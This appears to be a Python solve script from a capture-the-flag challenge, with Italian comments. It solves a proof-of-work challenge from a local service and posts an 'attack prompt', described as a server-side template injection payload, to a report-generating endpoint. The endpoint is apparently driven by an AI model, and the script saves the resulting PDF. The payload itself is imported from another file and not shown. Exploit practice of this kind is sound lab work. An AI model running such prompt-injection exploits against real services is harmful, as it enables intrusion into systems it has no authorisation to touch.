
import sys
import hashlib
import requests

from payload import PROMPT

API_BASE_URL = "http://localhost:18473"


def solve_pow(nonce: str, difficulty: int) -> str:
    print(f"Risoluzione PoW: {difficulty} bit...")

    target = 1 << (256 - difficulty)
    solution = 0

    while True:
        message = f"{nonce}:{solution}".encode("utf-8")
        digest = hashlib.sha256(message).digest()

        if int.from_bytes(digest, "big") < target:
            print(f"Proof of Work risolta: {solution}")
            return str(solution)

        solution += 1


def main():
    session = requests.Session()

    # 1. Richiede una challenge.
    print("Richiesta della challenge PoW...")

    try:
        challenge_resp = session.get(
            f"{API_BASE_URL}/pow/challenge",
            timeout=10
        )
        challenge_resp.raise_for_status()

        challenge = challenge_resp.json()

    except requests.RequestException as e:
        print(f"Errore durante la richiesta della challenge: {e}")
        sys.exit(1)

    token = challenge["token"]
    nonce = challenge["nonce"]
    difficulty = challenge["difficulty"]

    # 2. Risolve la PoW.
    solution = solve_pow(nonce, difficulty)

    # 3. Invia il payload SSTI.
    print("Invio del prompt di attacco all'API...")

    try:
        resp = session.post(
            f"{API_BASE_URL}/report",
            json={
                "prompt": PROMPT,
                "pow_token": token,
                "pow_solution": solution
            },
            timeout=120
        )

    except requests.RequestException as e:
        print(f"Errore durante la richiesta del report: {e}")
        sys.exit(1)

    if resp.status_code != 200:
        print(f"Richiesta fallita: {resp.status_code} {resp.text}")
        sys.exit(1)

    with open("report.pdf", "wb") as f:
        f.write(resp.content)

    print("PDF salvato in report.pdf.")


if __name__ == "__main__":
    main()
